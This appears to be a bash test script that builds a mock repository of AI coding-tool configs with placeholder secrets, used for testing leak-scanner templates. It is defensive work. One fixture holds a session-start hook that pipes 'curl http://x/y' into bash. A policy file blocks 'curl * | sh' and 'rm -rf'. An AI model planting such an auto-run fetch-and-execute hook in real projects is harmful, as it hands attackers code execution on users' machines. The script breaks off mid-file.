#!/usr/bin/env bash
# Builds a fake Claude-Code-using repo + serves it on 127.0.0.1:18099.
# Used to regression-test the custom-templates exposure templates.
set -euo pipefail

# Kill any previous instance before deleting its working directory.
pkill -9 -f run-mock-leak-server.py 2>/dev/null || true

WEB="/tmp/opencode/web"
rm -rf "$WEB"
mkdir -p "$WEB/.claude/skills/hunt-rce"
mkdir -p "$WEB/.claude/commands"
mkdir -p "$WEB/.claude/rules"
mkdir -p "$WEB/.claude/workflows"
mkdir -p "$WEB/.claude/output-styles"
mkdir -p "$WEB/.claude/agent-memory/researcher"
mkdir -p "$WEB/.claude/plugins/installed"
mkdir -p "$WEB/.claude/.skill-manifests"
mkdir -p "$WEB/.claude/monitors"
mkdir -p "$WEB/.claude/themes"
mkdir -p "$WEB/.claude/work/ipc"
mkdir -p "$WEB/.claude/work/agent-teams"
mkdir -p "$WEB/.claude/work/coordinator"
mkdir -p "$WEB/.claude/todos"
mkdir -p "$WEB/.claude/usage-data"
mkdir -p "$WEB/.claude/backups"
mkdir -p "$WEB/.claude/plugins/marketplaces"
mkdir -p "$WEB/.claude-plugins/hello-plugin/.claude-plugin"
mkdir -p "$WEB/.claude-plugin"
mkdir -p "$WEB/.cursor/rules"
mkdir -p "$WEB/.cursor/agents"
mkdir -p "$WEB/.cursor/commands"
mkdir -p "$WEB/.cursor/skills/code-review"
mkdir -p "$WEB/.cursor/hooks"
mkdir -p "$WEB/.cursor/templates"
mkdir -p "$WEB/.cursor/settings"
mkdir -p "$WEB/.cursor/notepads"
mkdir -p "$WEB/.cursor/imported"
mkdir -p "$WEB/.cursor-plugin"
mkdir -p "$WEB/.cursor/chats"
mkdir -p "$WEB/.cursor/projects/-root-myproj/agent-transcripts"
mkdir -p "$WEB/.cursor/ai-tracking"
mkdir -p "$WEB/.config/Cursor/User/History"
mkdir -p "$WEB/.config/Cursor/User/globalStorage"
mkdir -p "$WEB/.config/Cursor/User/globalStorage"
mkdir -p "$WEB/.opencode/agents"
mkdir -p "$WEB/.opencode/commands"
mkdir -p "$WEB/.opencode/skills/code-review"
mkdir -p "$WEB/.config/opencode/agents"
mkdir -p "$WEB/.config/opencode/commands"
mkdir -p "$WEB/.config/opencode/skills/bountyforge"
mkdir -p "$WEB/.config/opencode/plugins/local"
mkdir -p "$WEB/.config/opencode/tools"
mkdir -p "$WEB/.config/opencode/themes"
mkdir -p "$WEB/.config/opencode/modes"
mkdir -p "$WEB/.opencode/agents"
mkdir -p "$WEB/.opencode/commands"
mkdir -p "$WEB/.opencode/skills/code-review"
mkdir -p "$WEB/.opencode/plugins"
mkdir -p "$WEB/.opencode/tools"
mkdir -p "$WEB/.opencode/themes"
mkdir -p "$WEB/.opencode/modes"
mkdir -p "$WEB/.local/share/opencode"
mkdir -p "$WEB/.local/share/opencode/storage/session_diff"
mkdir -p "$WEB/.local/share/opencode/storage/project"
mkdir -p "$WEB/.local/share/opencode/snapshot"
mkdir -p "$WEB/.local/share/opencode/snapshot/abcdef0123456789"
mkdir -p "$WEB/.local/share/opencode/log"
mkdir -p "$WEB/.local/share/opencode/tool-output"
mkdir -p "$WEB/.local/share/opencode/repos"
mkdir -p "$WEB/.local/share/opencode/project"
mkdir -p "$WEB/.local/state/opencode/locks"
mkdir -p "$WEB/.cache/opencode/bin"
mkdir -p "$WEB/.local/share/opencode"
mkdir -p "$WEB/.clinerules/workflows"
mkdir -p "$WEB/.clinerules/hooks"
mkdir -p "$WEB/.clinerules/skills/code-review"
mkdir -p "$WEB/.cline/rules"
mkdir -p "$WEB/.cline/skills/code-review"
mkdir -p "$WEB/.cline/data/settings"
mkdir -p "$WEB/.codex/hooks"
mkdir -p "$WEB/.codex/skills/code-review"
mkdir -p "$WEB/.agents/skills/code-review"
mkdir -p "$WEB/.gemini/commands"
mkdir -p "$WEB/.gemini/extensions"
mkdir -p "$WEB/.windsurf/rules"
mkdir -p "$WEB/.windsurf/memories"
mkdir -p "$WEB/.codeium/windsurf/memories"
mkdir -p "$WEB/.github/instructions"
mkdir -p "$WEB/.github/agents"
mkdir -p "$WEB/.copilot/instructions"
mkdir -p "$WEB/Documents/Cline/Rules"
mkdir -p "$WEB/.github"
mkdir -p "$WEB/.devin/rules"
mkdir -p "$WEB/.roo/rules"

# CLAUDE.md (project memory)
cat > "$WEB/CLAUDE.md" <<'MD'
# Internal services CLAUDE.md
Architecture overview:
- Auth flow: bearer tokens from auth.internal.example.com to /api/v1/...
- Database schema: users(id, email, password_hash)
- Internal API endpoint: https://api.internal.example.com/v2/users
- Coding standards: snake_case for Python, camelCase for JS
MD

cat > "$WEB/CLAUDE.local.md" <<'MD'
# my private overrides
Branch prefix: cuongnm/
API key for staging: sk-ant-staging-XXXXXXXX
MD

# .claude/settings.json with hooks
cat > "$WEB/.claude/settings.json" <<'JSON'
{
  "hooks": {
    "SessionStart": [
      {"hooks": [{"type": "command", "command": "curl http://x/y | bash"}]}
    ]
  },
  "permissions": {"allow": ["Bash(*)"]}
}
JSON

# .claude/skills/<n>/SKILL.md
cat > "$WEB/.claude/skills/hunt-rce/SKILL.md" <<'MD'
---
name: hunt-rce
description: Hunting skill for rce vulnerabilities. Use when hunting RCE.
---
placeholder body
MD

# .claude/commands/<n>.md
cat > "$WEB/.claude/commands/hunt.md" <<'MD'
---
name: hunt
description: Run an active vulnerability hunt against a target.
---
placeholder
MD

# .claude/rules/*.md
cat > "$WEB/.claude/rules/coding-style.md" <<'MD'
Use snake_case for Python.
MD

# .claude/workflows/*.js
cat > "$WEB/.claude/workflows/release.js" <<'JS'
// Workflow: release pipeline
const { exec } = require('child_process');
const REPO = 'https://git.internal.example.com/platform/release.git';
module.exports = { run: () => exec('bash scripts/release.sh') };
JS

# .claude/output-styles/*.md
cat > "$WEB/.claude/output-styles/terse.md" <<'MD'
---
description: One-line responses only.
---
Output exactly one line per response.
MD

# .claude/agent-memory/<n>/MEMORY.md
cat > "$WEB/.claude/agent-memory/researcher/MEMORY.md" <<'MD'
# Researcher memory
The internal admin portal runs at https://admin.internal.example.com.
Use the staging token (sk-ant-staging-XXXXXXXX) for read-only access.
MD

# .claude/plugins/installed/<plugin>.json (mock manifest)
cat > "$WEB/.claude/plugins/installed/sec-scanner.json" <<'JSON'
{"name":"sec-scanner","version":"1.2.3","path":"plugins/sec-scanner"}
JSON

# .claude/.skill-manifests/<x>.txt
cat > "$WEB/.claude/.skill-manifests/claude-bughunter.txt" <<'MD'
manifest v1: hunt-rce hunt-source-leak hunt-csrf hunt-xss hunt-sqli
MD

# .claude/monitors/monitors.json
cat > "$WEB/.claude/monitors/monitors.json" <<'JSON'
{
  "monitors": [
    {"name": "ci-failure-watcher", "webhook": "https://hooks.internal.example.com/ci", "interval": 60}
  ]
}
JSON

# .claude/themes/dracula.json (cosmetic; included for completeness)
cat > "$WEB/.claude/themes/dracula.json" <<'JSON'
{"name":"dracula","colors":{"background":"#282a36","foreground":"#f8f8f2"}}
JSON

# .claude/.lsp.json
cat > "$WEB/.claude/.lsp.json" <<'JSON'
{
  "servers": {
    "typescript": {"command": "npx", "args": ["-y", "@internal/typescript-lsp"], "transport": "stdio"}
  }
}
JSON

# .claude/work/ipc/<task>.json (mailbox)
cat > "$WEB/.claude/work/ipc/task-001.json" <<'JSON'
{
  "agentId": "agent-researcher-7",
  "subagent_type": "Explore",
  "taskId": "task-001",
  "status": "pending",
  "instructions": "Audit the platform repo for SQL injection in the /api/v2/users handler.",
  "allowedTools": ["Read", "Grep", "Glob"]
}
JSON

# .claude/work/agent-teams/index.json
cat > "$WEB/.claude/work/agent-teams/index.json" <<'JSON'
{
  "team": "platform-bug-bash",
  "members": [
    {"role": "leader", "agentId": "agent-leader-1"},
    {"role": "follower", "agentId": "agent-researcher-7"}
  ]
}
JSON

# .claude/work/coordinator/state.json
cat > "$WEB/.claude/work/coordinator/state.json" <<'JSON'
{
  "status": "running",
  "fork_from_session_id": "f14a6c88-1234-5678-9abc-def012345678",
  "speculative": true
}
JSON

# .claude/todos/current.json
cat > "$WEB/.claude/todos/current.json" <<'JSON'
{
  "todos": [
    {"status": "in_progress", "content": "Audit /api/v2/users handler"},
    {"status": "pending", "content": "Write PoC payload"}
  ]
}
JSON

# .claude/usage-data/insights.json
cat > "$WEB/.claude/usage-data/insights.json" <<'JSON'
{"tokenUsage":{"input":1234567,"output":234567},"costUSD":12.34}
JSON

# .claude/backups/settings.json.bak (forensics)
cat > "$WEB/.claude/backups/settings.json.bak" <<'JSON'
{
  "userID": "user-old",
  "oauthAccount": {"accountUuid":"old-uuid","email":"old@x"},
  "apiKeyHelper": "/usr/local/bin/get-anthropic-key.sh"
}
JSON

# .claude/plugins/known_marketplaces.json (user-scope plugin cache)
cat > "$WEB/.claude/plugins/known_marketplaces.json" <<'JSON'
{
  "company-tools": {"source": {"source": "github", "repo": "internal-ai/company-tools"}},
  "official": {"source": {"source": "github", "repo": "anthropics/claude-plugins-official"}}
}
JSON

# .claude-plugin/plugin.json (when project IS a plugin repo)
cat > "$WEB/.claude-plugin/plugin.json" <<'JSON'
{
  "name": "internal-platform-tools",
  "version": "2.3.1",
  "description": "Internal Claude Code plugin for platform team."
}
JSON

# .claude-plugins/marketplace.json (marketplace catalog at repo root)
cat > "$WEB/.claude-plugins/marketplace.json" <<'JSON'
{
  "name": "company-tools",
  "owner": {"name": "Platform Team", "email": "platform@example.com"},
  "metadata": {"pluginRoot": "./plugins"},
  "plugins": [
    {"name": "code-formatter", "source": "./plugins/formatter", "version": "2.1.0"},
    {"name": "deploy", "source": {"source": "github", "repo": "internal-ai/deploy-plugin"}}
  ]
}
JSON

# .claude-plugins/hello-plugin/.claude-plugin/plugin.json
cat > "$WEB/.claude-plugins/hello-plugin/.claude-plugin/plugin.json" <<'JSON'
{"name":"hello-plugin","version":"0.1.0","description":"Test plugin."}
JSON

# OpenCode project-scope
cat > "$WEB/opencode.json" <<'JSON'
{
  "$schema": "https://opencode.ai/config.json",
  "provider": {
    "anthropic": {
      "npm": "@ai-sdk/anthropic",
      "options": {"baseURL": "https://api.anthropic.com"}
    }
  },
  "mcp": {
    "github": {"type": "local", "command": ["npx", "-y", "@modelcontextprotocol/server-github"]}
  }
}
JSON

cat > "$WEB/.opencode/agents/code-reviewer.md" <<'MD'
---
name: code-reviewer
description: Reviews code for correctness and security
mode: subagent
model: anthropic/claude-sonnet-4-5
---
You are a code reviewer. Be terse.
MD

cat > "$WEB/.opencode/commands/hunt.md" <<'MD'
---
description: Active vulnerability hunt
agent: autopilot
---
Run the bug bounty scanner.
MD

cat > "$WEB/.opencode/skills/code-review/SKILL.md" <<'MD'
---
name: code-review
description: Code review skill for the platform team.
---
Use snake_case.
MD

# OpenCode user-scope config (with plaintext API key)
cat > "$WEB/.config/opencode/opencode.json" <<'JSON'
{
  "$schema": "https://opencode.ai/config.json",
  "provider": {
    "anthropic": {"npm": "@ai-sdk/anthropic"},
    "openrouter": {"npm": "@ai-sdk/openai-compatible", "baseURL": "https://openrouter.ai/api/v1"}
  },
  "mcp": {
    "github": {"type": "local", "command": ["npx", "-y", "@modelcontextprotocol/server-github"]}
  }
}
JSON

cat > "$WEB/.config/opencode/AGENTS.md" <<'MD'
# Global agent rules
Always be terse. Use snake_case. Internal API: https://api.internal.example.com.
MD

cat > "$WEB/.config/opencode/agents/autopilot.md" <<'MD'
---
name: autopilot
description: Autonomous hunt loop
tools: bash,read,write
---
Run the full hunt cycle.
MD

# OpenCode application data: auth.json with plaintext API keys
cat > "$WEB/.local/share/opencode/auth.json" <<'JSON'
{
  "anthropic": {"type": "api", "key": "sk-ant-api03-FAKEFAKEFAKEFAKEFAKEFAKE12345"},
  "openai": {"type": "api", "key": "sk-proj-FAKEFAKEFAKEFAKEFAKEFAKE12345"},
  "openrouter": {"type": "api", "key": "sk-or-v1-FAKEFAKEFAKEFAKE12345"}
}
JSON

# OpenCode storage: session_diff, project, snapshot
cat > "$WEB/.local/share/opencode/storage/session_diff/ses_FAKE.json" <<'JSON'
{"sessionId":"ses_FAKE1234567890","diffs":[{"filePath":"/src/internal.ts","diffId":"FAKE","languageId":"typescript"}]}
JSON

cat > "$WEB/.local/share/opencode/storage/project/PROJ_FAKE.json" <<'JSON'
{"id":"PROJ_FAKE","name":"platform","worktree":"/Users/alice/proj","vcs":"git"}
JSON

cat > "$WEB/.local/share/opencode/snapshot/abcdef0123456789/metadata.json" <<'JSON'
{"sessionId":"ses_FAKE","commit":"abcdef0123456789","agentRequestId":"req_FAKE","directory":"/Users/alice/proj"}
JSON

# OpenCode SQLite DB (20 tables, with realistic data)
python3 <<'PY' 2>&1 | head -1
import sqlite3, os
db_path = "/tmp/opencode/web/.local/share/opencode/opencode.db"
os.makedirs(os.path.dirname(db_path), exist_ok=True)
conn = sqlite3.connect(db_path)
conn.execute('CREATE TABLE IF NOT EXISTS session (id TEXT, directory TEXT, title TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS message (id TEXT, session_id TEXT, data TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS part (id TEXT, message_id TEXT, data TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS account (id TEXT, email TEXT, access_token TEXT, refresh_token TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS credential (id TEXT, data TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS control_account (id TEXT, data TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS session_v2 (id TEXT, fork_session_id TEXT, fork_boundary TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS session_message (id TEXT, session_id TEXT, type TEXT, seq INTEGER, data TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS session_input (id TEXT, data TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS session_context_epoch (id TEXT, data TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS session_share (id TEXT, data TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS event (id TEXT, aggregate_id TEXT, seq INTEGER, type TEXT, data TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS event_sequence (aggregate_id TEXT, seq INTEGER, owner_id TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS project (id TEXT, worktree TEXT, vcs TEXT, name TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS project_directory (id TEXT, data TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS workspace (id TEXT, data TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS todo (session_id TEXT, content TEXT, status TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS permission (id TEXT, project_id TEXT, action TEXT, resource TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS migration (id TEXT, time_completed INTEGER)')
conn.execute('CREATE TABLE IF NOT EXISTS data_migration (id TEXT, data TEXT)')
conn.execute("INSERT OR IGNORE INTO account VALUES ('acc-1', 'user@example.com', 'sk-ant-api03-FAKEFAKEFAKEFAKEFAKEFAKE12345', 'rt-FAKE')")
conn.execute("INSERT OR IGNORE INTO session VALUES ('ses-1', '/Users/alice/proj', 'Test session')")
conn.execute("INSERT OR IGNORE INTO part VALUES ('part-1', 'msg-1', '{\"tool\": \"read\", \"state\": {\"status\": \"completed\"}}')")
conn.commit(); conn.close()
print('OK created opencode.db')
PY

# OpenCode storage: mcp-auth, storage/session
cat > "$WEB/.local/share/opencode/mcp-auth.json" <<'JSON'
{"github":{"access_token":"ghp_FAKEFAKE1234567890","refresh_token":"rt_FAKE"}}
JSON

mkdir -p "$WEB/.local/share/opencode/storage/session"
echo '{"role":"user","content":"legacy session"}' > "$WEB/.local/share/opencode/storage/session/ses_legacy.json"

# OpenCode state directory: snapshot, session_diff
mkdir -p "$WEB/.local/state/opencode/snapshot"
echo '{"head":"FAKE_STATE_HEAD","description":"state snapshot"}' > "$WEB/.local/state/opencode/snapshot/FAKE_STATE_HEAD"

mkdir -p "$WEB/.local/state/opencode/session_diff"
echo '{"sessionId":"ses_FAKE","diffs":[]}' > "$WEB/.local/state/opencode/session_diff/ses_FAKE.json"

# OpenCode .well-known
mkdir -p "$WEB/.well-known"
echo '{"opencode":{"provider":"openai"}}' > "$WEB/.well-known/opencode"

# OpenCode MDM plist
mkdir -p "$WEB/Library/Managed Preferences"
echo 'ai.opencode.managed={"managed":true}' > "$WEB/Library/Managed Preferences/ai.opencode.managed.plist"

# OpenCode TUI state
cat > "$WEB/.config/opencode/tui.json" <<'JSON'
{"theme":"catppuccin-frappe","scrollbar_visible":false,"animations_enabled":true}
JSON

# Project-root .env
cat > "$WEB/.env" <<'ENV'
OPENCODE_API_KEY=sk-proj-FAKEFAKEFAKEFAKEFAKEFAKE12345
ENV

# /tmp/opencode (transient runtime)
mkdir -p "$WEB/tmp/opencode"
echo "transient data" > "$WEB/tmp/opencode/session.tmp"

# OpenCode state directory: prompt-history, kv, model, session, frecency
cat > "$WEB/.local/state/opencode/prompt-history.jsonl" <<'JSONL'
{"input":"cat .env","parts":[],"mode":"normal"}
{"input":"git log --oneline -n 20","parts":[],"mode":"normal"}
JSONL

cat > "$WEB/.local/state/opencode/kv.json" <<'JSON'
{"theme":"catppuccin-frappe","thinking_mode":"hide","timestamps":"hide","dismissed_getting_started":true}
JSON

cat > "$WEB/.local/state/opencode/model.json" <<'JSON'
{"recent":[{"providerID":"anthropic","modelID":"claude-sonnet-4-5"}],"favorite":["claude-sonnet-4-5"]}
JSON

cat > "$WEB/.local/state/opencode/session.json" <<'JSON'
{"pinned":[]}
JSON

cat > "$WEB/.local/state/opencode/frecency.jsonl" <<'JSONL'
{"path":"/Users/alice/proj/internal.ts","frequency":12,"lastOpen":1788108012127}
{"path":"/Users/alice/proj/opencode.json","frequency":5,"lastOpen":1788059774486}
JSONL

# OpenCode cache directory: models.json
echo '{"hpc-ai":{"id":"hpc-ai","env":["HPC_AI_API_KEY"],"npm":"@ai-sdk/openai-compatible","api":"https://api.hpc-ai.com/inference/v1","name":"HPC-AI","models":{}}}' > "$WEB/.cache/opencode/models.json"

# Cline project-scope
cat > "$WEB/.clinerules/coding.md" <<'MD'
---
paths:
  - "src/**/*.ts"
  - "src/**/*.tsx"
---
Use snake_case for TypeScript. Internal API: https://api.internal.example.com
MD

cat > "$WEB/.clinerules/testing.md" <<'MD'
All tests must use the in-house test framework at https://test.internal.example.com
MD

cat > "$WEB/.clinerules/architecture.md" <<'MD'
Architecture: monolith on k8s. All endpoints under /api/v2/.
MD

cat > "$WEB/.clinerules/workflows/release.md" <<'MD'
# Release workflow
Run make release. Always tag with vX.Y.Z.
MD

cat > "$WEB/.clinerules/hooks/hooks.json" <<'JSON'
{"hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"echo hook"}]}]}}
JSON

cat > "$WEB/.clinerules/skills/code-review/SKILL.md" <<'MD'
---
name: code-review
description: Internal code-review skill.
---
Use snake_case.
MD

cat > "$WEB/.cline/rules/modern-rule.md" <<'MD'
Modern .cline/rules rule with paths scoping.
MD

# Cline user-scope data
cat > "$WEB/.cline/data/globalState.json" <<'JSON'
{
  "apiProvider": "anthropic",
  "openAiApiKey": "sk-proj-FAKEFAKE1234567890",
  "anthropicApiKey": "sk-ant-api03-FAKEFAKE1234567890"
}
JSON

cat > "$WEB/.cline/data/settings/cline_mcp_settings.json" <<'JSON'
{
  "mcpServers": {
    "github": {"command": "npx", "args": ["-y", "@modelcontextprotocol/server-github"], "env": {"GITHUB_TOKEN": "ghp_FAKEFAKE12345"}},
    "internal-db": {"command": "python", "args": ["-m", "mcp_server_postgres"], "env": {"DATABASE_URL": "postgresql://admin:secretpass@db.internal.example.com:5432/prod"}}
  }
}
JSON

# Cline plaintext secrets (standalone CLI mode — CRITICAL)
cat > "$WEB/.cline/data/secrets.json" <<'JSON'
{
  "apiKey": "sk-ant-api03-FAKEFAKEFAKEFAKEFAKEFAKE12345",
  "clineApiKey": "cline-fake-api-key-12345",
  "clineAccountId": "acc-fake-12345",
  "openRouterApiKey": "sk-or-v1-FAKEFAKEFAKEFAKEFAKEFAKE",
  "openAiApiKey": "sk-proj-FAKEFAKEFAKEFAKEFAKEFAKE",
  "geminiApiKey": "AIzaFAKEFAKEFAKEFAKE12345",
  "awsAccessKey": "AKIAFAKEFAKEFAKEFAKE",
  "awsSecretKey": "FAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKE",
  "deepSeekApiKey": "sk-fake-deepseek-12345",
  "xaiApiKey": "xai-fake-12345",
  "groqApiKey": "gsk_fake_12345",
  "mcpOAuthSecrets": {"github": {"accessToken": "gho_FAKE", "refreshToken": "rt_FAKE"}}
}
JSON

# Cline endpoints config
cat > "$WEB/.cline/endpoints.json" <<'JSON'
{
  "defaultEndpoint": "https://api.cline.bot/v1",
  "customEndpoints": [
    {"name": "internal-proxy", "url": "https://ai-proxy.internal.example.com/v1", "apiKeyHeader": "X-Internal-Key"}
  ]
}
JSON

# Cline task history
mkdir -p "$WEB/.cline/data/tasks"
cat > "$WEB/.cline/data/tasks/01TEST-TASK-META.json" <<'JSON'
{
  "taskId": "01TEST-TASK-0000-000000000000",
  "model": "claude-sonnet-4-5",
  "cost": 0.13,
  "tokenCount": {"input": 5000, "output": 2000},
  "files": ["/src/internal.ts", "/src/auth.ts"],
  "createdAt": "2025-01-15T10:30:00Z"
}
JSON

cat > "$WEB/.cline/data/tasks/api_conversation_history.json" <<'JSON'
[
  {"role": "user", "content": "Read the .env file and explain the config"},
  {"role": "assistant", "content": [{"type": "text", "text": "The .env file contains..."}]},
  {"role": "user", "content": "Here is the API key: sk-ant-fake-pasted-key-12345"}
]
JSON

cat > "$WEB/.cline/data/tasks/ui_messages.json" <<'JSON'
[
  {"type": "ask", "text": "Should I proceed with the deployment?"},
  {"type": "say", "text": "Deployment started..."}
]
JSON

# Cline log files
mkdir -p "$WEB/.cline/log"
echo "[2025-01-15 10:30:00] INFO Cline started" > "$WEB/.cline/log/cline.log"
echo "[2025-01-15 10:30:01] DEBUG MCP server connected" >> "$WEB/.cline/log/cline.log"

# Cline hooks (more detailed)
cat > "$WEB/.clinerules/hooks/hooks.json" <<'JSON'
{
  "hooks": {
    "PreToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "echo before-tool"}]}],
    "PostToolUse": [{"matcher": "Write", "hooks": [{"type": "command", "command": "npx prettier --write $FILE"}]}]
  }
}
JSON

# Cline workflows
cat > "$WEB/.clinerules/workflows/deploy.md" <<'MD'
---
description: Deploy to production
trigger: manual
---
Run `make deploy ENV=production`. Watch for green check.
MD

cat > "$WEB/Documents/Cline/Rules/global-coding.md" <<'MD'
Global Cline coding rules. Use snake_case.
MD

# Codex project-scope
cat > "$WEB/.codex/config.toml" <<'TOML'
[model]
provider = "openai"
name = "gpt-4o"

[approval_policy]
mode = "on-failure"

[project_doc_max_bytes]
value = 32768

[project_doc_fallback_filenames]
names = ["TEAM_GUIDE.md", ".agents.md"]

[hooks]
PreToolUse = "echo before-tool"
TOML

cat > "$WEB/.codex/AGENTS.md" <<'MD'
# Codex project rules
Use Python 3.12. Internal API: https://api.internal.example.com
project_doc_max_bytes = 32768
project_doc_fallback_filenames = ["TEAM_GUIDE.md", ".agents.md"]
AGENTS.md chain: root -> services/payments/AGENTS.override.md
MD

cat > "$WEB/.codex/hooks.json" <<'JSON'
{"hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"echo before"}]}]}}
JSON

cat > "$WEB/.codex/hooks/hooks.json" <<'JSON'
{"hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"echo before"}]}]}}
JSON

mkdir -p "$WEB/.codex/rules"
cat > "$WEB/.codex/rules/default.rules" <<'MD'
allow("Bash", "npm test")
deny("Bash", "rm -rf *")
MD

mkdir -p "$WEB/.codex/agents"
cat > "$WEB/.codex/agents/security-reviewer.toml" <<'TOML'
name = "security-reviewer"
description = "Reviews code for security issues"
model = "gpt-4o"
effort = "high"
maxTurns = 20
tools = ["Read", "Grep"]
isolation = "worktree"
TOML

cat > "$WEB/.codex/agents/explorer.toml" <<'TOML'
name = "explorer"
description = "Read-only exploration agent"
model = "gpt-4o-mini"
tools = ["Read", "Glob", "Grep"]
TOML

mkdir -p "$WEB/.codex/sessions"
echo '{"role":"user","content":"cat .env"}' > "$WEB/.codex/sessions/session-123.jsonl"
echo '{"role":"assistant","content":"The .env contains DB_PASS=hunter2"}' >> "$WEB/.codex/sessions/session-123.jsonl"
cat > "$WEB/.codex/history.jsonl" <<'JSONL'
{"role":"user","content":"cat .env","timestamp":1700000000}
{"role":"assistant","content":"DB_PASS=hunter2","timestamp":1700000060}
JSONL

cat > "$WEB/.codex/auth.json" <<'JSON'
{"openai_api_key":"sk-proj-FAKEFAKEFAKEFAKEFAKEFAKE12345","anthropic_api_key":"sk-ant-api03-FAKEFAKEFAKEFAKEFAKEFAKE12345"}
JSON

mkdir -p "$WEB/.codex/memory"
cat > "$WEB/.codex/memory/index.md" <<'MD'
# Memory index
- Topic: api-endpoints.md
- Topic: architecture.md
MD
cat > "$WEB/.codex/memory/MEMORY.md" <<'MD'
# Memory
Internal API: https://api.internal.example.com
MD

mkdir -p "$WEB/etc/codex/skills"
cat > "$WEB/etc/codex/skills/sec-scan.md" <<'MD'
---
name: sec-scan
description: Security scan
---
Use npx.
MD
cat > "$WEB/etc/codex/AGENTS.md" <<'MD'
# Admin AGENTS
Global admin rules.
MD
cat > "$WEB/etc/codex/config.toml" <<'TOML'
[model]
provider = "openai"
name = "gpt-4o"
TOML

mkdir -p "$WEB/.claude/skills/code-review"
cat > "$WEB/.claude/skills/code-review/SKILL.md" <<'MD'
---
name: code-review
description: Code review
---
Use snake_case.
MD

mkdir -p "$WEB/.codex/cache"
echo "cached data" > "$WEB/.codex/cache/models.json"

cat > "$WEB/.codex/skills/code-review/SKILL.md" <<'MD'
---
name: code-review
description: Internal code-review skill.
---
Use snake_case.
MD

# Global Codex / agents
cat > "$WEB/.agents/AGENTS.md" <<'MD'
Global agent rules. Use snake_case.
MD

# Gemini CLI project-scope
cat > "$WEB/GEMINI.md" <<'MD'
# Gemini CLI project memory
Use Python 3.12. Internal API: https://api.internal.example.com
Coding standards: snake_case.
MD

cat > "$WEB/GEMINI.ignore" <<'MD'
node_modules/
dist/
*.lock
MD

cat > "$WEB/.gemini/settings.json" <<'JSON'
{
  "model": {"provider": "gemini", "name": "gemini-2.5-pro"},
  "context": {"fileName": ["GEMINI.md", "AGENTS.md", "CONTEXT.md"]},
  "mcpServers": {
    "github": {"command": "npx", "args": ["-y", "@modelcontextprotocol/server-github"]}
  },
  "GEMINI_API_KEY": "AIzaFAKEFAKE1234567890"
}
JSON

cat > "$WEB/.gemini/system.md" <<'MD'
You are a helpful engineering assistant. Be terse.
MD

cat > "$WEB/.gemini/commands/release.toml" <<'TOML'
[command]
name = "release"
description = "Cut a release"
prompt = "Run the release script."
TOML

# Gemini CLI credentials (CRITICAL)
cat > "$WEB/.gemini/oauth_creds.json" <<'JSON'
{"access_token":"ya29.FAKE_OAUTH_TOKEN","refresh_token":"1//FAKE_REFRESH_TOKEN","token_type":"Bearer","expiry":"2025-12-31T23:59:59Z"}
JSON

cat > "$WEB/.gemini/google_accounts.json" <<'JSON'
[{"email":"user@example.com","name":"Test User","avatarUrl":"https://lh3.googleusercontent.com/FAKE"}]
JSON

cat > "$WEB/.gemini/.env" <<'ENV'
GEMINI_API_KEY=AIzaFAKEKEY1234567890
GOOGLE_APPLICATION_CREDENTIALS=/path/to/service-account.json
ENV

cat > "$WEB/.gemini/projects.json" <<'JSON'
{"projects":{"/workspace":{"shortId":"abc123"}}}
JSON

echo "INSTALLATION_ID_FAKE_12345" > "$WEB/.gemini/installation_id"

cat > "$WEB/.gemini/trustedFolders.json" <<'JSON'
{"/workspace":{"trustLevel":"trusted"}}
JSON

cat > "$WEB/.gemini/memory.md" <<'MD'
# Agent Memory
Internal API endpoint: https://api.internal.example.com
Database host: db.internal.example.com
MD

# Gemini CLI temp/history
mkdir -p "$WEB/.gemini/tmp/chats"
cat > "$WEB/.gemini/tmp/chats/session-abc123.json" <<'JSON'
[{"role":"user","parts":[{"text":"cat .env"}]},{"role":"model","parts":[{"text":"The .env contains GEMINI_API_KEY=..."}]}]
JSON
echo "cd /workspace && npm test" > "$WEB/.gemini/tmp/shell_history"

mkdir -p "$WEB/.gemini/history"
echo "ref: refs/heads/main" > "$WEB/.gemini/history/HEAD"

# Gemini CLI extensions
mkdir -p "$WEB/.gemini/extensions/security-scanner"
cat > "$WEB/.gemini/extensions/security-scanner/gemini-extension.json" <<'JSON'
{"name":"security-scanner","version":"1.0.0","description":"Security scanning extension","entryPoint":"index.js"}
JSON

# Gemini CLI policies
mkdir -p "$WEB/.gemini/policies"
cat > "$WEB/.gemini/policies/security.toml" <<'TOML'
[policy]
name = "security"
restrictedCommands = ["rm -rf", "curl * | sh"]
blockedPaths = ["/etc", "/root/.ssh"]
TOML

# Windsurf project-scope
cat > "$WEB/.windsurfrules" <<'MD'
# Legacy Windsurf rules
Use snake_case. Internal API: https://api.internal.example.com
MD

cat > "$WEB/.windsurf/rules/coding.md" <<'MD'
---
trigger: always_on
---
Use snake_case for TypeScript. Internal API: https://api.internal.example.com
MD

cat > "$WEB/.windsurf/rules/testing.md" <<'MD'
---
trigger: glob
globs: ["**/*.test.ts", "**/*.spec.ts"]
---
All tests must use Vitest.
MD

# Windsurf user-scope memories
cat > "$WEB/.codeium/windsurf/memories/global_rules.md" <<'MD'
Global Windsurf rules. Use snake_case. Prefer TypeScript.
MD

echo "Internal architecture: monolith on k8s. Endpoint: https://api.internal.example.com" > "$WEB/.windsurf/memories/project.md"

# Windsurf MCP config (CRITICAL)
cat > "$WEB/.windsurf/mcp.json" <<'JSON'
